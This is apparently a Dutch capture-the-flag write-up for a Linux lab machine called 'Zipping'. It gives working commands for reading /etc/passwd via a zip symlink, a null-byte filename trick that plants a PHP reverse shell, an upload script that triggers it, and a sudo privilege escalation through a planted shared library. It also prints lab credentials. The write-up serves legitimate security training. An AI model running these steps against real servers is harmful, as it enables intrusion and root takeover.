#import "/template.typ": article

#document(
  "/writeups/zipping.html",
  title: "Zipping",
  date: datetime(year: 2023, month: 10, day: 2),
  keywords: ("linux", "medium"),
)[
  #show: article

  Rondkijkend op de server is een opvallende de _work with us_ pagina. Hier is
  het mogelijk om bestanden te uploaden, om preciezer te zijn, zipfiles. In deze
  zipfile dient een PDF bestand te staan.

  Testen met hoe dit werkt en ik zie het volgende:

  - Met een lege PDF wordt er een asset op de server gemaakt in
    `/uploads/123...456/the_pdf_name.pdf`
  - PHP Code in de PDF wordt als code teruggegeven en niet uitgevoerd
  - Als ik meer dan een PDF in de zipfile stop krijg ik een error

  Wat verder ook opvalt is dat de store een `?page=products` url gebruikt.
  Mogelijk dat hier een LFI in zit. Als ik `page=../shop/products` ophaal krijg
  ik de products pagina terug, `page=../upload` is de upload pagina. Het lijkt
  er dus op dat hier een LFI inzit waarbij er altijd een `.php` achter geplakt
  wordt.

  = LFI + zipslip

  Met het testen van de upload lijkt zipslipping te werken, de commands:

  ```bash
  ln -s ../../../../../../../../etc/passwd zipslip_etc_pass.pdf
  zip --symlink zipslip_etc_pass.zip zipslip_etc_pass.pdf
  wget {the upload path} # returns the /etc/passwd file
  ```

  #quote[
    In het kort stop ik hier een symlink _as-is_ in een zipfile. Op de server
    waar de zipfile uitgepakt wordt staat dan een symlink naar een ander bestand
    op de server. Hiermee kan ik dus willekeurige bestanden op de server
    uitlezen.
  ]

  Dit is te gebruiken om langzaam maar zeker alle code op te halen zodat deze
  lokaal geanalyseerd kan worden. Het volgende haal ik hier uit:

  - De willekeurige waarde is een md5 hash van de zipfile
  - `sys_get_temp_dir()` wordt gebruikt voor het tijdelijk opslaan van de
    zipfile.
  - Een check dat er een enkele PDF in de zipfile staat. Als dit niet het geval
    is stop hier de code
  - De zipfile wordt uitgepakt met `7z e {zipfile} -o /tmp/uploads/{md5}`
  - De `/tmp/uploads/{md5}/*.pdf` word naar `uploads/{md5}/*.pdf` gekopieerd

  Nu is de `.pdf` check te passeren met een null-byte. Hiervoor maak ik een
  zipfile aan met daarin een `revshell.php0.pdf`, daarna met een hex editor heb
  ik de naam aangepast om de `0` om te zetten naar `0x00`. Letterlijk een byte
  met alleen maar 0 bits.

  Wat er nu gebeurt bij een upload is het volgende:

  - PHP Kijkt naar de naam, die is `revshell.php\0.pdf` en dus eindigt dit op
    `.pdf` en is valide
  - Bij het uitpakken wordt de naam gebruikt voor het bestand maar deze bevat
    een null-byte, wat het einde van de naam suggereert en dit schrijft dus een
    bestand genaamd `revshell.php` weg
  - PHP Probeert `revshell.php\0.pdf` te kopiëren maar deze bestaat niet en
    gooit een error

  Cruciaal is dat aan het eind hier wel een `/tmp/uploads/{md5}/revshell.php`
  bestaat. Kortom met de volgende code krijg ik uiteindelijk een revshell terug.

  ```bash
  #!/bin/bash

  # Settings
  file=special_phpinfo.zip
  uri=10.10.11.229


  md5=($( md5sum $file ))
  echo $md5

  echo "Uploading the payload"
  http -q -f POST $uri/upload.php \
    zipFile@$file \
    submit=''

  echo "Calling the payload"
  http $uri/shop/index.php?page=/tmp/uploads/$md5/revshell > outfile
  ```

  = PrivEsc

  Met een foothold kan er gezocht worden naar een privesc. In `functions.php`
  vind ik wel de gegevens voor de database maar hier vind ik niks interessants
  in.

  ```php
  $DATABASE_HOST = 'localhost';
  $DATABASE_USER = 'root';
  $DATABASE_PASS = 'MySQL_P@ssw0rd!';
  $DATABASE_NAME = 'zipping';
  ```

  Met `sudo -l` is wel te zien dat de huidige gebruiker een `/usr/bin/stock`
  applicatie mag draaien als root

  ```
  User rektsu may run the following commands on zipping:
      (ALL) NOPASSWD: /usr/bin/stock

  ```

  == /usr/bin/stock

  Deze applicatie vraagt om een wachtwoord, met ghidra zie ik vrij snel de tekst
  `St0ckM4nager` terug komen en dit is ook het wachtwoord om dit te draaien.
  Verder valt op dat een `'` meegeven een error geeft

  Ook is in Ghidra te zien dat er een `dlopen` call gedaan wordt na het geven
  van een wachtwoord, maar makkelijker is het om `strace` te gebruiken om
  precies te zien wat er opgehaald wordt na het inloggen.

  ```
  newfstatat(0, "", {st_mode=S_IFCHR|0620, st_rdev=makedev(0x88, 0x1), ...}, AT_EMPTY_PATH) = 0
  write(1, "Enter the password: ", 20Enter the password: )    = 20
  read(0, St0ckM4nager
  "St0ckM4nager\n", 1024)         = 13
  openat(AT_FDCWD, "/home/rektsu/.config/libcounter.so", O_RDONLY|O_CLOEXEC) = -1 ENOENT (No such file or directory)
  write(1, "\n================== Menu ======="..., 44
  ```

  Een `libcounter.so` wordt dus ingeladen uit `~/.config`. Dit is schrijfbaar
  voor de huidige user dus ik kan een eigen `libcounter.so` maken die een shell
  opent.

  ```c
  #include <stdio.h>
  #include <stdlib.h>

  // Load this on startup
  __attribute__((constructor))
  void setup() {
    system("/bin/bash");
  }
  ```

  Als ik nu het programma met sudo draai krijg ik het volgende:

  ```
  rektsu@zipping:/tmp/uploads/pe$ sudo /usr/bin/stock
  Enter the password: St0ckM4nager
  root@zipping:/tmp/uploads/pe# whoami
  root
  ```
]
